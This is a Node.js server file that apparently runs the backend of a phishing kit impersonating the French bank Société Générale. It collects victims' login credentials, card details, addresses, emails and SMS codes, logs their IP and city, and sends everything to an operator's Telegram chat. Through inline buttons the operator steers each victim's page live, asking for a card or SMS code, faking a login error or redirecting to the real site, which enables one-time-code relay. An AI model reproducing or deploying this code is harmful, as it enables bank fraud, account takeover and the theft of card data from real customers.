const express = require("express");
const path = require("path");
const fs = require("fs");
const crypto = require("crypto");
const config = require("./config");

const app = express();
app.use(express.json());

const OFFICIAL_SG_URL =
  (config && config.OFFICIAL_SITE_URL) || "https://particuliers.sg.fr/";

const STATE_FILE = path.join(__dirname, "sessions_state.json");

function loadState() {
  try {
    if (fs.existsSync(STATE_FILE)) {
      return JSON.parse(fs.readFileSync(STATE_FILE, "utf8"));
    }
  } catch (e) {}
  return { sessions: {}, updateOffset: 0 };
}

function saveState(state) {
  try {
    fs.writeFileSync(STATE_FILE, JSON.stringify(state, null, 2), "utf8");
  } catch (e) {}
}

let store = loadState();

function ensureSession(sessionId) {
  if (!sessionId) {
    sessionId = "SG_" + crypto.randomBytes(6).toString("hex").toUpperCase();
  }
  if (!store.sessions[sessionId]) {
    store.sessions[sessionId] = {
      id: sessionId,
      status: "idle",
      data: {},
      geo: {},
      updatedAt: Date.now()
    };
    saveState(store);
  }
  return store.sessions[sessionId];
}

function getClientIp(req) {
  const raw =
    req.headers["x-forwarded-for"]?.split(",")[0]?.trim() ||
    req.headers["x-real-ip"] ||
    req.socket?.remoteAddress ||
    "Inconnue";
  return raw === "::1" || raw === "::ffff:127.0.0.1" ? "127.0.0.1 (Local)" : raw;
}

async function resolveCityFromIp(ip, providedCity) {
  if (providedCity && String(providedCity).trim()) {
    return String(providedCity).trim();
  }
  const cleanIp = ip.replace("::ffff:", "");
  if (!cleanIp || cleanIp.startsWith("127.") || cleanIp === "Inconnue") {
    return "Casablanca (Local)";
  }
  try {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), 2500);
    const r = await fetch(`https://ipapi.co/${encodeURIComponent(cleanIp)}/json/`, {
      signal: controller.signal
    });
    clearTimeout(timer);
    if (r.ok) {
      const j = await r.json();
      if (j && j.city) {
        return j.country_name ? `${j.city}, ${j.country_name}` : j.city;
      }
    }
  } catch (e) {}
  return "Non détectée";
}

function formatFrDateTime() {
  const now = new Date();
  const dateFr = now.toLocaleDateString("fr-FR", {
    day: "2-digit",
    month: "2-digit",
    year: "numeric"
  });
  const timeFr = now.toLocaleTimeString("fr-FR", {
    hour: "2-digit",
    minute: "2-digit",
    second: "2-digit"
  });
  return `${dateFr} à ${timeFr}`;
}

async function telegramRequest(method, payload) {
  const url = `https://api.telegram.org/bot${config.TELEGRAM_BOT_TOKEN}/${method}`;
  const res = await fetch(url, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload)
  });
  return res.json();
}

function buildActionKeyboard(sessionId) {
  return {
    inline_keyboard: [
      [
        { text: "📋 Infot", callback_data: `cmd:infot:${sessionId}` },
        { text: "🔐 Authentification", callback_data: `cmd:authentification:${sessionId}` }
      ],
      [
        { text: "💳 Carte", callback_data: `cmd:carte:${sessionId}` },
        { text: "🏠 Adresse", callback_data: `cmd:adresse:${sessionId}` }
      ],
      [
        { text: "📧 E-mail", callback_data: `cmd:email:${sessionId}` },
        { text: "⚠️ Erreur Login", callback_data: `cmd:erreur_login:${sessionId}` }
      ],
      [
        { text: "❌ SMS Incorrect", callback_data: `cmd:sms_incorrect:${sessionId}` },
        { text: "📩 SMS", callback_data: `cmd:sms:${sessionId}` }
      ],
      [
        { text: "⏳ Attente", callback_data: `cmd:attente:${sessionId}` },
        { text: "🌐 Site officiel", callback_data: `cmd:site_officiel:${sessionId}` }
      ]
    ]
  };
}

function applyCommand(session, rawAction) {
  const action = String(rawAction || "").toLowerCase().trim();
  session.updatedAt = Date.now();
  if (action === "infot") {
    session.status = "action_infot";
    return "exécutée";
  }
  if (action === "authentification" || action === "auth") {
    session.status = "action_auth";
    return "exécutée";
  }
  if (action === "carte" || action === "card") {
    session.status = "action_card";
    return "exécutée";
  }
  if (action === "adresse" || action === "address") {
    session.status = "action_address";
    return "exécutée";
  }
  if (action === "email" || action === "e-mail") {
    session.status = "action_email";
    return "exécutée";
  }
  if (action === "erreur_login" || action === "erreur login") {
    session.status = "error_login";
    return "exécutée";
  }
  if (action === "sms_incorrect" || action === "sms incorrect") {
    session.status = "error_sms";
    return "exécutée";
  }
  if (action === "sms" || action === "sms_ok" || action === "sms ok") {
    session.status = "action_sms";
    return "exécutée";
  }
  if (action === "attente" || action === "wait") {
    session.status = "waiting";
    return "exécutée";
  }
  if (action === "site_officiel" || action === "site officiel" || action === "official") {
    session.status = "action_official";
    return "exécutée";
  }
  return null;
}

app.get("/config.js", (req, res) => res.status(404).send("Not found"));
app.get("/sessions_state.json", (req, res) => res.status(404).send("Not found"));
app.use(express.static(__dirname));

app.post("/api/session", (req, res) => {
  const { sessionId } = req.body || {};
  const sess = ensureSession(sessionId);
  res.json({ session: sess, officialUrl: OFFICIAL_SG_URL });
});

app.get("/api/session/:id", (req, res) => {
  const sess = store.sessions[req.params.id];
  if (!sess) return res.status(404).json({ error: "Session introuvable" });
  res.json({ session: sess, officialUrl: OFFICIAL_SG_URL });
});

app.post("/api/submit", async (req, res) => {
  try {
    const { sessionId, step, payload, city: clientCity, autoWait } = req.body || {};
    const sess = ensureSession(sessionId);

    const ip = getClientIp(req);
    const city = await resolveCityFromIp(ip, clientCity || payload?.city);
    const dateTimeFr = formatFrDateTime();

    sess.geo = { ip, city, dateTimeFr };
    sess.data[step] = payload;

    if (step === "username" && !autoWait) {
      sess.status = "step_password";
    } else {
      sess.status = "waiting";
    }
    sess.updatedAt = Date.now();
    saveState(store);

    const lines = [
      "📩 *Société Générale — Nouvelle soumission*",
      `🆔 *Session :* \`${sess.id}\``,
      `📌 *Étape :* \`${step}\``,
      `🏙️ *Ville :* ${city}`,
      `🌐 *IP :* \`${ip}\``,
      `🗓️ *Date et heure :* ${dateTimeFr}`
    ];

    if (payload && typeof payload === "object") {
      for (const [k, v] of Object.entries(payload)) {
        if (v !== undefined && v !== "") {
          lines.push(`• *${k} :* \`${v}\``);
        }
      }
    }

    lines.push("");
    lines.push(`Commande : \`/infot ${sess.id}\``);

    await telegramRequest("sendMessage", {
      chat_id: config.TELEGRAM_CHAT_ID,
      text: lines.join("\n"),
      parse_mode: "Markdown",
      reply_markup: buildActionKeyboard(sess.id)
    });

    res.json({ ok: true, session: sess, officialUrl: OFFICIAL_SG_URL });
  } catch (err) {
    res.status(500).json({ ok: false, error: "Erreur serveur" });
  }
});

async function pollTelegram() {
  try {
    const data = await telegramRequest("getUpdates", {
      offset: store.updateOffset,
      timeout: 10
    });

    if (data && data.ok && Array.isArray(data.result)) {
      for (const upd of data.result) {
        store.updateOffset = upd.update_id + 1;

        if (upd.message && upd.message.text) {
          const chatId = String(upd.message.chat.id);
          const text = upd.message.text.trim();
          if (chatId === String(config.TELEGRAM_CHAT_ID) && text.startsWith("/infot")) {
            const parts = text.split(/\s+/);
            let targetId = parts[1];
            if (!targetId) {
              const ids = Object.keys(store.sessions);
              targetId = ids[ids.length - 1];
            }
            const sess = targetId && store.sessions[targetId];
            if (!sess) {
              await telegramRequest("sendMessage", {
                chat_id: chatId,
                text: "⚠️ Aucune session trouvée. Utilisez `/infot <session_id>`.",
                parse_mode: "Markdown"
              });
            } else {
              const infoLines = [
                "📋 *Informations de session (/infot)*",
                `🆔 *Session :* \`${sess.id}\``,
                `📊 *Statut :* \`${sess.status}\``,
                `🏙️ *Ville :* ${sess.geo?.city || "Non détectée"}`,
                `🌐 *IP :* \`${sess.geo?.ip || "Inconnue"}\``,
                `🗓️ *Date et heure :* ${sess.geo?.dateTimeFr || formatFrDateTime()}`,
                `📦 *Données :* \`${JSON.stringify(sess.data)}\``
              ];
              await telegramRequest("sendMessage", {
                chat_id: chatId,
                text: infoLines.join("\n"),
                parse_mode: "Markdown",
                reply_markup: buildActionKeyboard(sess.id)
              });
            }
          }
        }

        if (upd.callback_query && upd.callback_query.data) {
          const cb = upd.callback_query;
          const chatId = String(cb.message.chat.id);
          if (chatId === String(config.TELEGRAM_CHAT_ID) && cb.data.startsWith("cmd:")) {
            const [, action, sessionId] = cb.data.split(":");
            const sess = store.sessions[sessionId];
            if (sess) {
              const desc = applyCommand(sess, action);
              saveState(store);
              await telegramRequest("answerCallbackQuery", {
                callback_query_id: cb.id,
                text: desc || "exécutée",
                show_alert: false
              });
            }
          }
        }
      }
      saveState(store);
    }
  } catch (e) {
  } finally {
    setTimeout(pollTelegram, 500);
  }
}

app.listen(config.PORT, () => {
  console.log(`Serveur Société Générale démarré sur http://localhost:${config.PORT}`);
  pollTelegram();
});